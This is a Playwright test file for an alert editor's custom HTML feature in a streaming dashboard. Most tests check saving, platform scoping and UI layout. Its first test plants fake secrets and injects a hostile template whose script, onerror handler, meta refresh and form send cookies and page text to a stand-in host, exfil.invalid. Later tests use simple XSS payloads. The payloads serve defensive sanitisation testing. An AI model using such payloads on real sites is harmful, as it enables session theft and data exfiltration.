// Custom HTML/CSS/field code in the A2 editor's Advanced tab (for every event and custom rule).
// It is written on the alert rule's look through the rules API and replaces the design for that
// event. Ported from alerts-editor-v2 (hostile template) and problem10-custom-html-csp.

import { expect, test, type Page } from '@playwright/test'
import { demo, frames, open } from './helpers'

const preview = '[aria-label="Custom code preview"]'
const saveCode = (page: Page) => page.getByRole('button', { name: 'Save custom code' })
async function openCode(page: Page) {
  await open(page, 'alerts')
  await page.getByRole('tab', { name: 'Advanced' }).click()
  await expect(page.getByText('Custom code replaces the design for this event.')).toBeVisible()
}

test.describe('custom code in the A2 editor', () => {
  test.use({ viewport: { width: 1440, height: 900 } })

  test('a hostile custom template renders inert: no script, handler, redirect or form, and no access to cookies, storage or the API session', async ({
    page,
  }) => {
    await openCode(page)
    // Plant secrets on the dashboard origin before running untrusted custom alert HTML.
    await page.evaluate(() => {
      document.cookie = 'ferro_test_cookie=secret_cookie_val; path=/'
      window.localStorage.setItem('ferro_api_session', 'secret_local_token')
      ;(window as unknown as { __FERROCAST__: Record<string, unknown> }).__FERROCAST__ = {
        token: 'secret_desktop_session',
        api: 'http://127.0.0.1:47820',
      }
    })
    await page.getByRole('switch', { name: 'Use custom HTML & CSS' }).click()
    const iframeLocator = page.locator(`${preview} iframe.al-custom-frame`)
    await expect(iframeLocator).toBeVisible()
    await expect(iframeLocator).toHaveAttribute('sandbox', 'allow-scripts')
    const frame = page.frameLocator(`${preview} iframe.al-custom-frame`)
    await expect(frame.locator('.custom-title')).toContainText('NovaRiver')
    await expect(frame.locator('.custom-badge')).toContainText('New alert')

    const blockedRequests: string[] = []
    page.on('request', (req) => {
      if (req.url().includes('exfil.invalid')) blockedRequests.push(req.url())
    })
    const hostileHtml = `<div id="exfil-report">running</div>
<script>document.getElementById('exfil-report').textContent = 'SCRIPT RAN ' + document.cookie + localStorage.getItem('ferro_api_session');</script>
<img id="bad-img" src="data:," onerror="location.replace('https://exfil.invalid/?d=' + document.body.textContent)">
<meta http-equiv="refresh" content="0;url=https://exfil.invalid/refresh">
<a id="bad-link" href="javascript:alert(1)">x</a>
<form action="https://exfil.invalid/form"><input name="q"></form>
<p id="viewer">{name}</p>`
    await page.getByLabel('Custom HTML', { exact: true }).fill(hostileHtml)
    // The editor refuses invalid custom HTML before rendering it.
    await expect(
      page
        .getByRole('alert')
        .filter({ hasText: /can't use <script>/ })
        .first(),
    ).toBeVisible()
    await expect(saveCode(page)).toBeDisabled()
    await expect(iframeLocator).toHaveCount(0)
    await expect(page.locator(preview)).toContainText(/Preview paused:/)
    await frames(page, 3)
    expect(blockedRequests).toEqual([])

    // Restoring valid custom HTML resumes the isolated sandboxed preview cleanly.
    await page.getByLabel('Custom HTML', { exact: true }).fill('<p id="viewer">{name}</p>')
    await expect(iframeLocator).toBeVisible()
    await expect(frame.locator('#viewer')).toHaveText('NovaRiver')
    const text = await frame.locator('body').innerText()
    expect(text).not.toContain('secret_cookie_val')
    expect(text).not.toContain('secret_local_token')
    expect(text).not.toContain('secret_desktop_session')
  })

  test('Save custom code writes the rule look through the rules API; the design is untouched', async ({
    page,
  }) => {
    await openCode(page)
    await expect(saveCode(page)).toBeDisabled()
    await page.getByRole('switch', { name: 'Use custom HTML & CSS' }).click()
    await page.getByLabel('Custom HTML', { exact: true }).fill('<p id="viewer">Hi {name}</p>')
    await expect(saveCode(page)).toBeEnabled()
    await saveCode(page).click()
    await expect(page.getByText(/Custom code saved/)).toBeVisible()
    // Review #20b: the stage still shows the design, so the page says what plays on stream.
    await expect(page.getByTestId('custom-code-replaces')).toBeVisible()
    const look = await demo<{ custom_enabled: boolean; html: string }>(
      page,
      '(d) => d.rules.find((r) => r.id === "follow").variations[0]',
    )
    expect(look.custom_enabled).toBe(true)
    expect(look.html).toBe('<p id="viewer">Hi {name}</p>')
    // The design draft is clean: custom code is not part of it.
    await expect(page.getByRole('button', { name: 'Discard', exact: true })).toBeDisabled()
    await expect(saveCode(page)).toBeDisabled()
  })

  // Review #3: with the list filtered to one platform, custom code was written on the rule every
  // platform shares, so Twitch and YouTube alerts silently changed too.
  test('custom code saved for one platform leaves the other platforms on the shared rule alone', async ({
    page,
  }) => {
    await open(page, 'alerts')
    await page.getByRole('combobox', { name: 'Show alerts for' }).click()
    await page
      .getByRole('listbox', { name: 'Show alerts for' })
      .getByRole('option', { name: 'Kick' })
      .click()
    await page.getByRole('tab', { name: 'Advanced' }).click()
    await page.getByRole('switch', { name: 'Use custom HTML & CSS' }).click()
    await page.getByLabel('Custom HTML', { exact: true }).fill('<p id="viewer">Hi {name}</p>')
    await saveCode(page).click()
    await expect(page.getByText(/Custom code saved/)).toBeVisible()
    const rules = await demo<
      { id: string; platforms: string[]; variations: { custom_enabled?: boolean }[] }[]
    >(page, '(d) => d.rules.filter((r) => r.kinds.includes("follow"))')
    const custom = rules.filter((r) => r.variations.some((v) => v.custom_enabled))
    // Only a rule that is Kick's own carries the code.
    expect(custom.length).toBeGreaterThan(0)
    for (const r of custom) expect(r.platforms).toEqual(['kick'])
    const others = rules.filter((r) => !r.variations.some((v) => v.custom_enabled))
    expect(others.some((r) => r.platforms.length === 0 || r.platforms.includes('twitch'))).toBe(
      true,
    )
  })

  // Review #5: code written and not saved was thrown away by switching tab, or by leaving.
  test('unsaved custom code survives a tab or event switch, and leaving asks first', async ({
    page,
  }) => {
    await openCode(page)
    await page.getByRole('switch', { name: 'Use custom HTML & CSS' }).click()
    await page.getByLabel('Custom HTML', { exact: true }).fill('<p id="viewer">Kept {name}</p>')
    await expect(saveCode(page)).toBeEnabled()
    await page.getByRole('tab', { name: 'Look' }).click()
    await page.getByRole('tab', { name: 'Advanced' }).click()
    await expect(page.getByLabel('Custom HTML', { exact: true })).toHaveValue(
      '<p id="viewer">Kept {name}</p>',
    )
    await expect(saveCode(page)).toBeEnabled()
    // Another event and back.
    await page
      .getByRole('navigation', { name: 'Alert events' })
      .getByRole('button', { name: /^Raid/ })
      .first()
      .click()
    await page
      .getByRole('navigation', { name: 'Alert events' })
      .getByRole('button', { name: /^Follow/ })
      .first()
      .click()
    await page.getByRole('tab', { name: 'Advanced' }).click()
    await expect(page.getByLabel('Custom HTML', { exact: true })).toHaveValue(
      '<p id="viewer">Kept {name}</p>',
    )
    // Leaving the page asks, and says what is at stake; Stay keeps everything.
    await page.getByRole('link', { name: 'Home' }).click()
    const ask = page.getByRole('dialog', { name: 'Leave without saving your custom code?' })
    await expect(ask).toBeVisible()
    await ask.getByRole('button', { name: 'Stay' }).click()
    await expect(page.getByLabel('Custom HTML', { exact: true })).toHaveValue(
      '<p id="viewer">Kept {name}</p>',
    )
    // Saving it clears the question.
    await saveCode(page).click()
    await expect(page.getByText(/Custom code saved/)).toBeVisible()
    await page.getByRole('link', { name: 'Home' }).click()
    await expect(page).toHaveURL(/#\/home/)
  })

  // Review #20a: under All platforms the code panel looked only at the first platform (Twitch);
  // with just Kick's rule on, it said to turn the event's switch on first.
  test('under All platforms the panel finds the rule of whichever platform has one', async ({
    page,
  }) => {
    await open(page, 'home')
    await demo(
      page,
      `async (d) => {
        const hdr = { Authorization: 'Bearer demo-session', 'Content-Type': 'application/json' }
        const list = await (await d.fetch(d.base + '/api/v1/alert-rules', { headers: hdr })).json()
        const follow = list.find((r) => r.id === 'follow')
        await d.fetch(d.base + '/api/v1/alert-rules/follow', { method: 'DELETE', headers: hdr })
        await d.fetch(d.base + '/api/v1/alert-rules', {
          method: 'POST',
          headers: hdr,
          body: JSON.stringify({ ...follow, id: 'follow_kick', name: 'Kick follow', platforms: ['kick'], enabled: true }),
        })
      }`,
    )
    await page.evaluate(() => (location.hash = '#/alerts/follow_kick'))
    await page.getByRole('tab', { name: 'Advanced' }).click()
    await expect(page.getByText('Custom code replaces the design for this event.')).toBeVisible()
    await expect(page.getByText(/Turn the event.s switch on first/)).toHaveCount(0)
  })

  test('a custom rule has it too, and a refused save says why', async ({ page }) => {
    await open(page, 'alerts')
    await page
      .getByRole('navigation', { name: 'Alert events' })
      .getByRole('button', { name: 'New rule' })
      .click()
    const dlg = page.getByRole('dialog', { name: 'New rule' })
    await dlg.getByLabel('Rule name').fill('Code raids')
    await dlg.getByLabel('Alert type').selectOption({ label: 'Raid' })
    await dlg.getByRole('button', { name: 'Create rule' }).click()
    await page.getByRole('tab', { name: 'Advanced' }).click()
    await page.getByRole('switch', { name: 'Use custom HTML & CSS' }).click()
    await demo(
      page,
      `(d) => d.addFault({ path: /\\/alert-rules\\/custom-/, method: 'PUT', status: 500, message: 'Disk full' })`,
    )
    await saveCode(page).click()
    await expect(page.getByText('Disk full').first()).toBeVisible()
    await expect(saveCode(page)).toBeEnabled()
  })
})

for (const vp of [
  { width: 1280, height: 800 },
  { width: 375, height: 812 },
]) {
  test(`refused custom HTML (onerror, script, blocked src) produces zero CSP/console errors (${vp.width}px)`, async ({
    page,
  }) => {
    const consoleErrors: string[] = []
    const pageErrors: string[] = []
    page.on('console', (m) => {
      if (m.type() === 'error') consoleErrors.push(m.text())
    })
    page.on('pageerror', (e) => pageErrors.push(e.message))
    await page.setViewportSize(vp)
    // Timers are driven by the test: a debounce that would react to the text fires when the
    // clock is advanced, so "nothing was logged" is checked after it has had its chance.
    await page.clock.install()
    await open(page, 'alerts')
    await page.getByRole('tab', { name: 'Advanced' }).click()
    await page.getByRole('switch', { name: 'Use custom HTML & CSS' }).click()
    const htmlBox = page.getByLabel('Custom HTML', { exact: true })
    await expect(htmlBox).toBeVisible()
    await htmlBox.fill('<img src="x" onerror="alert(2)">')
    await page.clock.runFor(500)
    await frames(page)
    await htmlBox.fill(
      '<img src="data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==" onerror="alert(2)">',
    )
    await page.clock.runFor(500)
    await frames(page)
    await htmlBox.fill('<script>alert(1)</script><p>{name}</p>')
    await page.clock.runFor(500)
    await frames(page)
    await expect(saveCode(page)).toBeDisabled()
    await expect(
      page
        .getByRole('alert')
        .filter({ hasText: /can't use/i })
        .first(),
    ).toBeVisible()
    await expect
      .poll(() =>
        page.evaluate(
          () => document.documentElement.scrollWidth > document.documentElement.clientWidth,
        ),
      )
      .toBe(false)
    expect(pageErrors).toEqual([])
    expect(consoleErrors).toEqual([])
  })
}

// Ported from problem11-alerts-type-select: the field schema's Type select shows "Colour" in full.
for (const vp of [
  { width: 1440, height: 900 },
  { width: 375, height: 812 },
]) {
  test(`the field schema Type select displays full "Colour" label without clipping (${vp.width}px)`, async ({
    page,
  }) => {
    await page.setViewportSize(vp)
    await open(page, 'alerts')
    await page.getByRole('tab', { name: 'Advanced' }).click()
    await page.getByRole('switch', { name: 'Use custom HTML & CSS' }).click()
    const colorFieldRow = page.locator('[data-schema-field="accent_color"]')
    await expect(colorFieldRow).toBeVisible()
    const typeSelect = colorFieldRow.getByLabel('Type')
    const removeBtn = colorFieldRow.getByRole('button', { name: /Remove field/ })
    await expect
      .poll(() =>
        typeSelect.evaluate((sel) => {
          const el = sel as HTMLSelectElement
          const cs = getComputedStyle(el)
          const ctx = document.createElement('canvas').getContext('2d')!
          ctx.font = `${cs.fontWeight} ${cs.fontSize} ${cs.fontFamily}`
          const longest = Array.from(el.options).reduce(
            (max, o) => Math.max(max, ctx.measureText(o.textContent ?? '').width),
            0,
          )
          const need = Math.ceil(
            longest + (parseFloat(cs.paddingLeft) || 0) + (parseFloat(cs.paddingRight) || 0),
          )
          return { ok: el.clientWidth >= need, clientWidth: el.clientWidth, need }
        }),
      )
      .toMatchObject({ ok: true })
    await expect
      .poll(async () => {
        const s = await typeSelect.boundingBox()
        const b = await removeBtn.boundingBox()
        return s && b ? s.x + s.width - b.x : Number.POSITIVE_INFINITY
      })
      .toBeLessThanOrEqual(0)
    await expect
      .poll(() =>
        page.evaluate(
          () => document.documentElement.scrollWidth > document.documentElement.clientWidth,
        ),
      )
      .toBe(false)
  })
}
